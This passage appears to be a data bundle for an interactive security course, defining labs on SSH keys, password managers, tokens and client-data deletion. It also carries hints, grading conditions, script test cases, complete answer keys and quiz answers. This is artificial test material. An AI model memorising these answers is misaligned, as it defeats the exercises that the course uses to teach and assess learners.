!keylocked(/home/learner/.ssh/northpier)",html:"The key has no passphrase, so whoever copies the file can use it. Add one: <code>ssh-keygen -p -f ~/.ssh/northpier</code>."},{k:"if",cond:"exists(/home/learner/.ssh/id_ed25519)",html:"You have made the standard key. For this client, name the file with <code>-f ~/.ssh/northpier</code>."},{k:"cmd",re:"ssh-keygen .*-N ",fl:"",html:"The passphrase now stands in your history. Leave <code>-N</code> out, and let the program ask."}],hints:["<code>ssh-keygen</code> with <code>-t</code> for the type, <code>-f</code> for the file, and <code>-C</code> for a comment.","<code>ssh-keygen -t ed25519 -f ~/.ssh/northpier -C &quot;learner northpier 2026-11&quot;</code>","It asks twice for a passphrase. Choose one, for example <code>shellschool</code>, and remember it. Do not press Enter on an empty line."],learnHtml:"You know this from module 3, lab 5. New is the reason for one key for each client, and <code>IdentitiesOnly</code> in the next task. The passphrase protects the private half, for the day on which somebody copies it.",answer:{steps:["It asks twice for a passphrase.","Choose one, for example <code>shellschool</code>, and remember it.","Do not press Enter on an empty line."]},titleHtml:"Make an SSH key for this client only: type ed25519, file <code>~/.ssh/northpier</code>, with a passphrase"},{id:"conf",title:"Write an entry `northpier-jump` into `~/.ssh/config`: host `jump01`, user `tester`, this key, and only this key",type:"simulated_state",condition:"has(/home/learner/.ssh/config, /Host\\s+northpier-jump\\b[\\s\\S]*HostName\\s+jump01/i) && has(/home/learner/.ssh/config, /User\\s+tester/i) && has(/home/learner/.ssh/config, /IdentityFile\\s+(~|\\/home\\/learner)\\/\\.ssh\\/northpier\\b/i) && has(/home/learner/.ssh/config, /IdentitiesOnly\\s+yes/i)",see:{t:"One SSH key for each client",id:"s-one-ssh-key-for-each-client"},near:[{k:"if",cond:"has(/home/learner/.ssh/config, /northpier\\.pub/)",html:"<code>IdentityFile</code> names the private key, without <code>.pub</code>."},{k:"if",cond:"has(/home/learner/.ssh/config, /northpier-jump/) && !has(/home/learner/.ssh/config, /IdentitiesOnly\\s+yes/i)",html:"Nearly. Without <code>IdentitiesOnly yes</code>, ssh would offer all your keys."}],hints:["The file is <code>~/.ssh/config</code>. An entry begins with <code>Host northpier-jump</code>, and the lines below it are indented.","Four lines: <code>HostName jump01</code>, <code>User tester</code>, <code>IdentityFile ~/.ssh/northpier</code>, <code>IdentitiesOnly yes</code>.","<code>nano ~/.ssh/config</code>, or <code>printf &#39;Host northpier-jump\\n  HostName jump01\\n  User tester\\n  IdentityFile ~/.ssh/northpier\\n  IdentitiesOnly yes\\n&#39; &gt;&gt; ~/.ssh/config</code>"],learnHtml:"With this file you type one short name, and ssh knows server, user and key. <code>IdentitiesOnly</code> makes sure that it offers this key and no other.",answer:{cmds:["printf 'Host northpier-jump\\n  HostName jump01\\n  User tester\\n  IdentityFile ~/.ssh/northpier\\n  IdentitiesOnly yes\\n' >> ~/.ssh/config"]},titleHtml:"Write an entry <code>northpier-jump</code> into <code>~/.ssh/config</code>: host <code>jump01</code>, user <code>tester</code>, this key, and only this key"},{id:"login",title:"Bring the public key to the server, and sign in with `ssh northpier-jump`, without the password of the server",detail:"`ssh-copy-id`. The password of tester is `shellschool`.",type:"simulated_state",condition:"ssh-auth == publickey",see:{t:"One SSH key for each client",id:"s-one-ssh-key-for-each-client"},near:[{k:"if",cond:"ssh-auth == password",html:"You came in with the password. The server does not know your key yet: <code>ssh-copy-id -i ~/.ssh/northpier.pub tester@jump01</code>."},{k:"cmd",re:"ssh-copy-id .*northpier-jump",fl:"",html:"That works, too, because the name is in your config."}],hints:["<code>ssh-copy-id -i ~/.ssh/northpier.pub tester@jump01</code>. Say yes to the fingerprint. The password is shellschool.","Then <code>ssh northpier-jump</code>. Now it asks for the passphrase of <strong>your key</strong>, not for the password of the server.","Leave the server with <code>exit</code>."],learnHtml:"The server must know the public half. <code>ssh-copy-id</code> puts it into the right file there. For this one time you need the password of the server.",answer:{cmds:["ssh-copy-id -i ~/.ssh/northpier.pub tester@jump01","ssh northpier-jump","exit"]},titleHtml:"Bring the public key to the server, and sign in with <code>ssh northpier-jump</code>, without the password of the server",detailHtml:"<code>ssh-copy-id</code>. The password of tester is <code>shellschool</code>."},{id:"limit",title:"The key may do more than you need. On `jump01`, put `restrict,pty` and a space in front of it in `~/.ssh/authorized_keys`. Then sign in once more",type:"simulated_state",condition:'hostLike(jump01, /home/tester/.ssh/authorized_keys, /^restrict,(from="[^"]*",)?pty(,from="[^"]*")? ssh-ed25519 \\S+/m) && laterLike(/^(?!(cat|less|ls|grep|tail|head)\\b).*authorized_keys/ >> /^ssh .*northpier-jump/) && ssh-auth == publickey',see:{t:"One SSH key for each client",id:"s-one-ssh-key-for-each-client"},near:[{k:"if",cond:"hostLike(jump01, /home/tester/.ssh/authorized_keys, /ssh-ed25519 \\S+ .*restrict/)",html:"The options belong to the beginning of the line, in front of <code>ssh-ed25519</code>. At the end they are only a comment."},{k:"if",cond:"hostLike(jump01, /home/tester/.ssh/authorized_keys, /^restrict ssh-/m)",html:"With <code>restrict</code> alone, you get no proper terminal. Write <code>restrict,pty</code>."},{k:"if",cond:"!hostLike(jump01, /home/tester/.ssh/authorized_keys, /ssh-ed25519 \\S+/)",html:"The key itself is gone or damaged. Copy it again with <code>ssh-copy-id</code>."},{k:"if",cond:"hostLike(jump01, /home/tester/.ssh/authorized_keys, /^restrict,pty ssh-/m)",html:"The line is right. Now prove that you still get in: leave the server, and <code>ssh northpier-jump</code>."}],hints:["The options stand at the beginning of the line, in front of <code>ssh-ed25519</code>, separated by commas.","Sign in with <code>ssh northpier-jump</code>, then <code>nano ~/.ssh/authorized_keys</code>. The line shall begin with <code>restrict,pty ssh-ed25519</code>. Leave with <code>exit</code>, and test it with <code>ssh northpier-jump</code>.","In one line: <code>ssh northpier-jump &quot;sed -i &#39;s/^ssh-ed25519/restrict,pty ssh-ed25519/&#39; ~/.ssh/authorized_keys&quot;</code>, then <code>ssh northpier-jump</code>"],learnHtml:"Whoever steals this key could not only sign in. He could also use the server as a tunnel into the network of the client. <code>restrict</code> switches everything off, and <code>pty</code> gives you back only the terminal.",answer:{cmds:[`ssh northpier-jump "sed -i 's/^ssh-ed25519/restrict,pty ssh-ed25519/' ~/.ssh/authorized_keys"`,"ssh northpier-jump","exit"]},titleHtml:"The key may do more than you need. On <code>jump01</code>, put <code>restrict,pty</code> and a space in front of it in <code>~/.ssh/authorized_keys</code>. Then sign in once more"},{id:"agent",title:"Typing the passphrase every time is tiring. Start the agent and give it the key, but only for one hour",type:"simulated_state",condition:"typed(/ssh-add .*-t ?(1h|3600|60m).*northpier/)",see:{t:"The agent",id:"s-the-agent"},near:[{k:"cmd",re:"^ssh-add (?!.*-t)",fl:"",html:"The key would now stay open until you sign out. Remove it with <code>ssh-add -D</code>, and add it with <code>-t 1h</code>."},{k:"cmd",re:"^ssh-agent *$",fl:"",html:"The agent has only printed what your shell should know. <code>eval $(ssh-agent)</code> lets the shell read it."}],hints:["First start the agent: <code>eval $(ssh-agent)</code>.","<code>ssh-add</code> gives it the key. The option <code>-t</code> sets the time.","<code>eval $(ssh-agent)</code>, then <code>ssh-add -t 1h ~/.ssh/northpier</code>"],learnHtml:"The agent remembers the opened key for you. With a time limit, it also forgets it again, for example while you are at lunch.",answer:{cmds:["eval $(ssh-agent)","ssh-add -t 1h ~/.ssh/northpier"]},titleHtml:"Typing the passphrase every time is tiring. Start the agent and give it the key, but only for one hour"},{id:"old",title:"In `~/.ssh` lies a key of a job that is over. Whose? Delete both parts of it",type:"simulated_state",condition:"gone(/home/learner/.ssh/westmoor) && gone(/home/learner/.ssh/westmoor.pub) && exists(/home/learner/.ssh/northpier)",see:{t:"One SSH key for each client",id:"s-one-ssh-key-for-each-client"},near:[{k:"if",cond:"gone(/home/learner/.ssh/westmoor) && exists(/home/learner/.ssh/westmoor.pub)",html:"The private half is gone. Delete the public one as well."},{k:"if",cond:"gone(/home/learner/.ssh/northpier)",html:"You have deleted the new key. Make it again, and copy it to the server."}],hints:["<code>ls ~/.ssh</code> and <code>cat ~/.ssh/westmoor.pub</code>: a university, from March.","Two files belong together: <code>westmoor</code> and <code>westmoor.pub</code>.","<code>rm ~/.ssh/westmoor ~/.ssh/westmoor.pub</code>. In real life, also tell the client which public key he can remove."],learnHtml:"Old keys are doors to places where you have no business any more. The comment in the public half tells you which one it is.",answer:{cmds:["rm ~/.ssh/westmoor ~/.ssh/westmoor.pub"]},titleHtml:"In <code>~/.ssh</code> lies a key of a job that is over. Whose? Delete both parts of it"},{id:"token",title:"`~/notes/tokens.csv` lists the tokens of the team. One of them can do everything, never ends, and nobody has used it since last year. Which one do you revoke?",type:"answer_submitted",prompt:"Name",accept:["simon-test"],see:{t:"Tokens",id:"s-tokens"},near:[{k:"ans",v:"ci-build",html:"It may write, but only into one repository, it ends in January, and it was used today."}],hints:["The columns are name, rights, end, and last use.","Look for &quot;never&quot;.","<strong>simon-test</strong> can do everything, never ends, and was used for the last time in February 2025."],learnHtml:"Read the table like a thief: with which of these could you do the most, and for how long?",answer:{v:"simon-test"},titleHtml:"<code>~/notes/tokens.csv</code> lists the tokens of the team. One of them can do everything, never ends, and nobody has used it since last year. Which one do you revoke?"},{id:"place",title:"**Case Desk**: where do these seven secrets belong?",type:"simulated_state",condition:"deck(place)",see:{t:"A password manager",id:"s-a-password-manager"},near:[{k:"if",cond:"deck.place == no",html:"Some cards need another look. The reason stands on each of them."}],hints:["Open the <strong>Case Desk</strong>.","What you need daily goes into the manager. What you need when everything is gone goes on paper, into a safe.","Paper: the passphrase of the manager, and the recovery codes. Delete: the old SSH key, and the test account. All others: password manager."],learnHtml:"Not every secret belongs into the manager. Some must survive it, and some should not exist any more.",answer:{steps:["Paper: the passphrase of the manager, and the recovery codes.","Delete: the old SSH key, and the test account.","All others: password manager."]},titleHtml:"<strong>Case Desk</strong>: where do these seven secrets belong?"}],flags:[],quiz:[{id:"q1",prompt:"What is the main advantage of a password manager?",options:["Every account gets its own long password, and you remember only one","Passwords no longer have to be secret","It changes all passwords every day","You can use the same strong password everywhere, and never have to change it"],correct:0,explanation:"If one site loses its passwords, only this one is affected. Nobody can remember fifty long passwords, so people without a manager repeat them.",promptHtml:"What is the main advantage of a password manager?",optionsHtml:["Every account gets its own long password, and you remember only one","Passwords no longer have to be secret","It changes all passwords every day","You can use the same strong password everywhere, and never have to change it"],explHtml:"If one site loses its passwords, only this one is affected. Nobody can remember fifty long passwords, so people without a manager repeat them."},{id:"q2",prompt:"Why does an SSH key need a passphrase?",options:["Whoever copies the file still cannot use it","It makes the connection to the server safer against listeners","Without one, the server refuses it"],correct:0,explanation:"The file alone opens nothing. That matters on the day on which the laptop is gone, or a backup lies in the wrong place.",promptHtml:"Why does an SSH key need a passphrase?",optionsHtml:["Whoever copies the file still cannot use it","It makes the connection to the server safer against listeners","Without one, the server refuses it"],explHtml:"The file alone opens nothing. That matters on the day on which the laptop is gone, or a backup lies in the wrong place."},{id:"q3",prompt:"Why one key for each client, and not one for all?",options:["Many servers accept a key only once, and then it is used up","Servers accept a key only once","You can remove one client without touching the others"],correct:2,explanation:"The public key on two servers is the same text, so two clients could find out that they have the same tester. And at the end of a job you delete exactly one key.",promptHtml:"Why one key for each client, and not one for all?",optionsHtml:["Many servers accept a key only once, and then it is used up","Servers accept a key only once","You can remove one client without touching the others"],explHtml:"The public key on two servers is the same text, so two clients could find out that they have the same tester. And at the end of a job you delete exactly one key."},{id:"q4",prompt:"A scanner finds nothing in your notes. Is everything fine?",options:["Yes, as long as you use the newest version of the scanner and all of its rules","No, it knows only patterns. A sentence with a password in it looks harmless","Yes, that is what it is made for"],correct:1,explanation:'"The word for the wifi is ..." has no equal sign and no known form. The better rule: no secret ever gets into a note.',promptHtml:"A scanner finds nothing in your notes. Is everything fine?",optionsHtml:["Yes, as long as you use the newest version of the scanner and all of its rules","No, it knows only patterns. A sentence with a password in it looks harmless","Yes, that is what it is made for"],explHtml:"&quot;The word for the wifi is ...&quot; has no equal sign and no known form. The better rule: no secret ever gets into a note."},{id:"q5",prompt:"Which token would you like to find on a lost laptop?",options:["One with all rights, but with a complicated name","One without an end date, protected by a good file name","One for one repository, which ends next week"],correct:2,explanation:"Few rights and a short life make the damage small. Both are decided when the token is made, not when the laptop is lost.",promptHtml:"Which token would you like to find on a lost laptop?",optionsHtml:["One with all rights, but with a complicated name","One without an end date, protected by a good file name","One for one repository, which ends next week"],explHtml:"Few rights and a short life make the damage small. Both are decided when the token is made, not when the laptop is lost."}],groups:[{title:"What a thief would find",checks:["scan","miss"]},{title:"The store",checks:["init","insert","gen","clean"]},{title:"Keys",checks:["key","conf","login","limit","agent"]},{title:"Old things",checks:["old","token","place"]}],walk:`<ol>
<li><code>gitleaks dir notes -v</code>.</li>
<li>Read <code>northpier.md</code> with your own eyes.</li>
<li><code>pass init learner@saltmarsh.example</code>.</li>
<li><code>pass insert northpier/portal</code>.</li>
<li><code>pass generate northpier/report-archive 24</code>.</li>
<li>Clean the notes.</li>
<li><code>ssh-keygen</code> with <code>-t</code>, <code>-f</code> and <code>-C</code>.</li>
<li>Write the entry in <code>~/.ssh/config</code>.</li>
<li><code>ssh-copy-id</code>, then <code>ssh northpier-jump</code>.</li>
<li><code>restrict,pty</code> in <code>authorized_keys</code>, and sign in again.</li>
<li><code>ssh-agent</code> and <code>ssh-add -t 1h</code>.</li>
<li>Look at the comment of the old key, and delete both files.</li>
<li>Find the token without an end.</li>
<li>Case Desk: seven secrets.</li>
</ol>
`,lessonHtml:`<p>A tester holds the keys of many houses. An attacker who gets your laptop does not get one firm, he gets all your clients at once. Most of these secrets do not lie in a safe. They stand in notes, in a chat, in a script, in <code>~/.ssh</code> since two years. This lab brings order into them.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to find secrets in your own files, and what a scanner cannot see</li>
<li>How a password manager for the terminal works</li>
<li>How to use one protected SSH key for each client</li>
<li>What makes a token harmless or dangerous</li>
</ul>
<h2 id="s-search-yourself-first">Search yourself first</h2>
<pre><code class="language-bash">gitleaks dir ~/notes -v
</code></pre>
<p>You know this program from lab 8. It searches for <strong>patterns</strong>: <code>password = ...</code>, keys that begin with <code>-----BEGIN</code>, tokens with a known form. In a sentence like &quot;the word for the wifi is ...&quot; there is no pattern, so it stays silent. A scan without findings is good news, but no proof.</p>
<p>The rule that needs no scanner: <strong>a secret never goes into a note.</strong> The note says where it is.</p>
<pre><code>- password: pass northpier/portal
</code></pre>
<h2 id="s-a-password-manager">A password manager</h2>
<p>A <strong>password manager</strong> keeps all secrets in one encrypted store. You remember one long passphrase, and the program remembers the rest. That makes it possible that every account has its own long password. If one site is robbed, the others are safe.</p>
<p>There are programs with windows and with synchronisation. Every one of them is better than none. Here you use <code>pass</code>, &quot;the standard unix password manager&quot;. It is small: each password is a file, encrypted with your <strong>gpg</strong> key, in the folder <code>~/.password-store</code>.</p>
<pre><code class="language-bash">pass init learner@saltmarsh.example     # once: with which key?
pass insert northpier/portal            # a password that exists already
pass generate northpier/archive 24      # a new one, 24 characters
pass show northpier/portal              # show it
pass -c northpier/portal                # copy it, for 45 seconds
pass                                    # the tree of names
pass rm -r northpier                    # the job is over
</code></pre>
<p>The <strong>names</strong> of the files are not encrypted. So do not call an entry &quot;ceo-private-mail&quot;.</p>
<p>A script can fetch a secret when it runs, and nothing stands in the file:</p>
<pre><code class="language-bash">CHAT_TOKEN=$(pass show team/chat) bin/notify.sh &quot;scan finished&quot;
</code></pre>
<p>What about the passphrase of the manager itself? Learn it by heart, and keep a copy on paper in a safe, in another place. The same is true for the <strong>recovery codes</strong> of a second factor.</p>
<h2 id="s-one-ssh-key-for-each-client">One SSH key for each client</h2>
<p>An SSH key has two halves. The public one goes to the server, the private one never leaves your computer. Four rules:</p>
<ol>
<li><strong>One key for each client.</strong> At the end you delete exactly one. And two clients cannot see that they have the same tester.</li>
<li><strong>A passphrase.</strong> Then the file alone is worthless to a thief.</li>
<li>A <strong>comment</strong> that says what it is for, with a date.</li>
<li>Better still: a hardware key (<code>ed25519-sk</code>). The private half then lives in a small device that has to be touched.</li>
</ol>
<pre><code class="language-bash">ssh-keygen -t ed25519 -f ~/.ssh/northpier -C &quot;learner northpier 2026-11&quot;
ssh-copy-id -i ~/.ssh/northpier.pub tester@jump01
</code></pre>
<p><code>~/.ssh/config</code> remembers which key belongs to which server:</p>
<pre><code>Host northpier-jump
  HostName jump01
  User tester
  IdentityFile ~/.ssh/northpier
  IdentitiesOnly yes
</code></pre>
<p>After that, <code>ssh northpier-jump</code> is enough. <code>IdentitiesOnly yes</code> is important when you have many keys: without it, ssh offers all of them, one after the other. The server sees your whole collection, and may close the door after five wrong ones.</p>
<h3 id="s-less-than-everything">Less than everything</h3>
<p>A key that opens a shell also opens tunnels: with <code>ssh -L</code> and <code>ssh -D</code>, somebody who has stolen it reaches the whole network behind the server. On the server, in <code>~/.ssh/authorized_keys</code>, options in front of a key limit it:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Effect</th>
</tr>
</thead>
<tbody><tr>
<td><code>restrict</code></td>
<td>nothing but running commands: no tunnels, no forwarding, no terminal</td>
</tr>
<tr>
<td><code>pty</code></td>
<td>after <code>restrict</code>: allows a terminal again</td>
</tr>
<tr>
<td><code>from=&quot;198.51.100.40&quot;</code></td>
<td>only from this address, for example the VPN of your firm</td>
</tr>
<tr>
<td><code>command=&quot;/usr/bin/backup&quot;</code></td>
<td>always this one program, whatever the other side asks for</td>
</tr>
<tr>
<td><code>expiry-time=&quot;20261127&quot;</code></td>
<td>useless after this day. Put in the end of the job</td>
</tr>
</tbody></table></div>
<pre><code>restrict,pty,from=&quot;198.51.100.40&quot;,expiry-time=&quot;20261127&quot; ssh-ed25519 AAAA... learner northpier 2026-11
</code></pre>
<h2 id="s-the-agent">The agent</h2>
<p>The <strong>agent</strong> keeps opened keys in memory, so that you type the passphrase once:</p>
<pre><code class="language-bash">eval $(ssh-agent)
ssh-add -t 1h ~/.ssh/northpier     # forget it after one hour
ssh-add -l                         # what does it hold?
ssh-add -D                         # forget everything
</code></pre>
<p>Without <code>-t</code>, the key stays open until you sign out. And be careful with <strong>agent forwarding</strong> (<code>ssh -A</code>): it lets the administrator of the other server use your open keys as long as you are signed in. For a jump through a server, <code>ProxyJump</code> (<code>ssh -J</code>) is the safe way.</p>
<h2 id="s-tokens">Tokens</h2>
<p>A <strong>token</strong> is a password for a program. It is as dangerous as its rights and as its age. Three questions for each one:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Good</th>
<th>Bad</th>
</tr>
</thead>
<tbody><tr>
<td>What may it do?</td>
<td>read one thing</td>
<td>everything</td>
</tr>
<tr>
<td>How long?</td>
<td>weeks</td>
<td>never ends</td>
</tr>
<tr>
<td>Who uses it?</td>
<td>known, used yesterday</td>
<td>nobody knows</td>
</tr>
</tbody></table></div>
<p>A token that nobody needs any more is not deleted from your file, it is <strong>revoked</strong> at the service that made it. Only then the door is shut.</p>
<h2 id="s-the-second-factor">The second factor</h2>
<p>Many services want a code from an app, too. It is calculated from a secret and the time, and changes every 30 seconds. <code>oathtool --totp -b SECRET</code> does the same in the terminal. If you store that secret in the same manager as the password, both factors lie in one box. It is comfortable, and it is weaker. Decide it on purpose, and for the mail account decide against it.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.passwordstore.org/" target="_blank" rel="noopener noreferrer">pass, the standard unix password manager</a></li>
<li><a href="https://man.openbsd.org/ssh_config" target="_blank" rel="noopener noreferrer">ssh_config(5)</a></li>
<li><a href="https://man.openbsd.org/ssh-add" target="_blank" rel="noopener noreferrer">ssh-add(1), with -t</a></li>
<li><a href="https://pages.nist.gov/800-63-4/sp800-63b.html" target="_blank" rel="noopener noreferrer">NIST SP 800-63B-4, Digital Identity Guidelines: Authentication</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"11-client-data",title:"The data of your clients",summary:"Give every client an encrypted box, look under the surface of a hard disk and an SSD, and find out why deleting is harder than it looks.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["luks","ssd","secure deletion","trim","retention","privacy"],objectives:["Keep the data of one client in one encrypted volume","Explain why overwriting does not work on an SSD","Find all copies of a file","Destroy data by destroying the key"],standards:{nist:["SP 800-88r2","SP 800-111"],cwe:["CWE-226","CWE-311","CWE-459"],cis:["Control 3"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["crypto","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner",apps:["terminal","flash","casedesk","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Rachel Moore",body:"Westmoor University has asked if we have deleted their data. I said yes. Please make sure that this is true. And somebody has downloaded a list of customers from Northpier. Where is it now?",icon:"flash"},crypto:{disk:[{name:"vdc",size:"20G",luks:["shellschool"],files:{"README.txt":`Encrypted volume for Northpier. Nothing of another client in here.
`}},{name:"vde",size:"20G",luks:["Old-Westmoor-19"],files:{"results.txt":`Results of the test in spring
`}}]},toolbox:{scripts:[{id:"overdue",path:"/home/learner/overdue.sh",cwd:"/home/learner",cases:[{id:"found",run:"bash overdue.sh clients.csv 2026-11-18 | cat",code:0,out:"Westmoor University"},{id:"only",run:"bash overdue.sh clients.csv 2026-11-18 | grep -c .",code:0,out:"^1$"},{id:"all",run:"bash overdue.sh clients.csv 2026-12-28 | grep -c .",code:0,out:"^3$"},{id:"edge",run:"bash overdue.sh clients.csv 2026-12-27 | grep -c .",code:0,out:"^2$"},{id:"none",run:"bash overdue.sh clients.csv 2026-09-01 | wc -l",code:0,out:"^0$"}]}],drives:[{name:"sdb",at:"/mnt/archive",kind:"hdd",size:"2T"},{name:"nvme1n1",at:"/mnt/work",kind:"ssd",size:"1T"}],decks:[{id:"how",title:"How does it go away?",head:"Seven things to delete",intro:"The right way depends on where the data lies. When do you overwrite, when do you destroy the key, and when do you ask somebody else?",choices:["Overwrite the file","Delete and trim","Destroy the key","Ask the firm that has it"],cards:[{id:"hdd",text:"One single file on an old **hard disk** that is not encrypted. The disk stays in use.",a:"Overwrite the file",no:"A hard disk writes in place. So `shred` reaches exactly the sectors where the file was.",why:"`shred -u` works here. On modern file systems with snapshots, look for these as well."},{id:"luks",text:"A whole encrypted disk of a client whose job is over.",a:"Destroy the key",no:"Without the key, 1 TB of data is 1 TB of noise, and it takes a second. On a hard disk the key is gone. On an SSD, an old copy of the key slot can survive inside the drive, so the passphrase must be strong and must die with the job, and the drive gets its own secure erase before it leaves the house.",why:"`cryptsetup erase`. And do not forget a backup of the header."},{id:"ssd",text:"A file on an **SSD** that is not encrypted. The computer stays in use.",a:"Delete and trim",no:"Overwriting only makes new copies on an SSD. The best that you can do with a single file: delete it, and tell the drive which pages are free.",why:"It is no full guarantee. That is why client data belongs onto an encrypted volume from the first minute."},{id:"cloud",text:"A copy of the results in the online storage of your firm.",a:"Ask the firm that has it",no:"You see only a folder. Copies, versions and backups lie with the provider. Delete it there, and look into the contract about how long backups are kept.",why:"Delete it, empty the bin, and know from the contract how long the backups live."},{id:"vm",text:"The virtual machine in which you did the test. Its file lies in your encrypted home folder.",a:"Delete and trim",no:"Delete the machine with all its snapshots. The rest is protected by the encryption of the disk below, and trim cleans the pages.",why:"With all snapshots. The noise that remains can only be read by somebody who has your key."},{id:"mail",text:"An attachment with results that you have sent to the client.",a:"Ask the firm that has it",no:"It lies on two mail servers and in their backups. That is one reason why results do not travel by mail without encryption.",why:"Ask both sides to delete it. Next time, send it encrypted: then only the password has to disappear."},{id:"phone",text:"Photos of the server room on your company phone, which is encrypted and will be given to a colleague.",a:"Destroy the key",no:"Resetting a modern phone does exactly that: it throws away the key of the storage.",why:"The factory reset of a modern phone throws the key away."}]}]},files:[{path:"/home/learner/overdue.sh",mode:"755",age:3,content:`#!/bin/bash
# overdue.sh: whose data should have been deleted already?
# Use: overdue.sh LIST [DAY]     without a day: today
day=\${2:-$(date +%F)}
tail -n +2 "$1" | while IFS=, read -r client end keep; do
  last=$end
  echo "$client: $last"
done
`},{path:"/home/learner/clients.csv",age:5,content:`client,end,keep_days
Northpier Ferries,2026-11-27,30
Westmoor University,2026-06-05,90
Harbour Museum,2026-10-02,60
`},{path:"/home/learner/Downloads/customers.csv",age:1,content:`id;name;phone
3001;Grace Holland;555-0142
3002;Peter Vance;555-0177
3003;Nora Whitlock;555-0109
`},{path:"/home/learner/engagements/northpier",dir:!0},{path:"/mnt/archive",dir:!0},{path:"/mnt/archive/customers.csv",age:1,content:`id;name;phone
3001;Grace Holland;555-0142
3002;Peter Vance;555-0177
3003;Nora Whitlock;555-0109
`},{path:"/mnt/archive/music-list.txt",age:90,content:`Sea Shanties, volume 2
The Lighthouse Band, Live
`},{path:"/mnt/work",dir:!0},{path:"/mnt/work/customers.csv",age:1,content:`id;name;phone
3001;Grace Holland;555-0142
3002;Peter Vance;555-0177
3003;Nora Whitlock;555-0109
`},{path:"/mnt/work/notes.md",age:2,content:`# Work

Nothing about clients in here, please.
`},{path:"/home/learner/.local/share/Trash/files/customers (1).csv",age:1,content:`id;name;phone
3001;Grace Holland;555-0142
3002;Peter Vance;555-0177
`},{path:"/home/learner/.cache/sheet-viewer/recent-88123.tmp",age:1,content:`id;name;phone
3001;Grace Holland;555-0142
`},{path:"/home/learner/deletions.md",age:40,content:`# What we have deleted

| Date | Client | What | How | Checked |
|---|---|---|---|---|
| 2026-09-14 | Tea and Books | volume /dev/vdd | cryptsetup erase | luksDump: no key slots |
`}]},checks:[{id:"due",title:"You calculated such dates in module 25 by hand. Let a script do it for all clients: finish `overdue.sh`, so that it prints only the clients whose time is **over**",detail:"Try it: `bash overdue.sh clients.csv 2026-11-18` must print one client, and with 2026-12-28 all three. On the last day itself, nobody is late yet.",type:"simulated_state",condition:"script.overdue == ok",see:{t:"How long may you keep it?",id:"s-how-long-may-you-keep-it"},near:[{k:"if",cond:"script.overdue == only",html:"On 18 November, only one client is late. Has every line its days added, and is it compared with <code>$day</code>?"},{k:"if",cond:"script.overdue == found",html:"On 18 November, Westmoor University must be in the output: 5 June plus 90 days was in September."},{k:"if",cond:"script.overdue == edge",html:"On the last day itself, nobody is late yet. The day must be <strong>greater</strong> than the last one."},{k:"if",cond:"script.overdue == all",html:"On 28 December, all three are late. Do you use the day that stands behind the list, <code>$day</code>?"},{k:"if",cond:"script.overdue == none",html:"On 1 September, nobody was late yet, so nothing may be printed, not even an empty line."}],hints:["<code>cat overdue.sh</code>. It prints every client, with the end of the job. Two things are missing: the days to keep, and the comparison.","The last day is <code>last=$(date -d &quot;$end +$keep days&quot; +%F)</code>. Dates in this form can be compared like words: <code>[[ &quot;$day&quot; &gt; &quot;$last&quot; ]]</code>.","The loop then has: <code>last=$(date -d &quot;$end +$keep days&quot; +%F)</code>, and <code>if [[ &quot;$day&quot; &gt; &quot;$last&quot; ]]; then echo &quot;$client: $last&quot;; fi</code>"],learnHtml:"Each contract names an end, and how many days you may keep the data after it. A script that anybody can start is better than one good memory.",answer:{cmds:[`sed -i 's/^  last=.*/  last=$(date -d "$end +$keep days" +%F)/; s/^  echo .*/  if [[ "$day" > "$last" ]]; then echo "$client: $last"; fi/' overdue.sh`,"bash overdue.sh clients.csv"]},titleHtml:"You calculated such dates in module 25 by hand. Let a script do it for all clients: finish <code>overdue.sh</code>, so that it prints only the clients whose time is <strong>over</strong>",detailHtml:"Try it: <code>bash overdue.sh clients.csv 2026-11-18</code> must print one client, and with 2026-12-28 all three. On the last day itself, nobody is late yet."},{id:"open",title:"`/dev/vdc` is the encrypted volume for Northpier. Open it under the name `northpier`, and mount it at `~/engagements/northpier`",detail:"The passphrase is `shellschool`.",type:"simulated_state",condition:"exists(/home/learner/engagements/northpier/README.txt) && luks(vdc, open)",see:{t:"One client, one box",id:"s-one-client-one-box"},near:[{k:"if",cond:"luks(vdc, open) && !exists(/home/learner/engagements/northpier/README.txt)",html:"The volume is open. Now mount it: <code>sudo mount /dev/mapper/northpier ~/engagements/northpier</code>."},{k:"cmd",re:"mount \\/dev\\/vdc",fl:"",html:"That is the locked disk. After opening, the readable one is <code>/dev/mapper/northpier</code>."},{k:"cmd",re:"luksFormat",fl:"",html:"Stop! That would make a new, empty volume and destroy the old one. You want to open it."}],hints:["First <code>sudo cryptsetup open DEVICE NAME</code>. The passphrase of the volume is shellschool, too.","Then <code>sudo mount /dev/mapper/NAME FOLDER</code>.","<code>sudo cryptsetup open /dev/vdc northpier</code>, then <code>sudo mount /dev/mapper/northpier ~/engagements/northpier</code>"],learnHtml:"The volume exists already, and it is locked. Opening gives you a new device under <code>/dev/mapper</code>. Mounting makes a folder out of it.",answer:{cmds:["sudo cryptsetup open /dev/vdc northpier","sudo mount /dev/mapper/northpier ~/engagements/northpier"]},titleHtml:"<code>/dev/vdc</code> is the encrypted volume for Northpier. Open it under the name <code>northpier</code>, and mount it at <code>~/engagements/northpier</code>",detailHtml:"The passphrase is <code>shellschool</code>."},{id:"move",title:"Move `~/Downloads/customers.csv` into this volume",type:"simulated_state",condition:"exists(/home/learner/engagements/northpier/customers.csv) && gone(/home/learner/Downloads/customers.csv) && luks(vdc, open)",see:{t:"One client, one box",id:"s-one-client-one-box"},near:[{k:"cmd",re:"^mv",fl:"",html:"&quot;Permission denied&quot;? The folder of the volume belongs to root. Put <code>sudo</code> in front."},{k:"cmd",re:"^(sudo )?cp ",fl:"",html:"Now it lies in both places. Delete the one in Downloads."},{k:"if",cond:"exists(/home/learner/engagements/northpier/customers.csv) && !luks(vdc, open)",html:"The volume is not open. You have only put the file into the empty folder below it."}],hints:["<code>sudo mv FROM TO</code>","<code>sudo mv ~/Downloads/customers.csv ~/engagements/northpier/</code>"],learnHtml:"The list with real names lies in the folder for downloads, next to holiday photos. It belongs into the box. The volume belongs to root, so you need 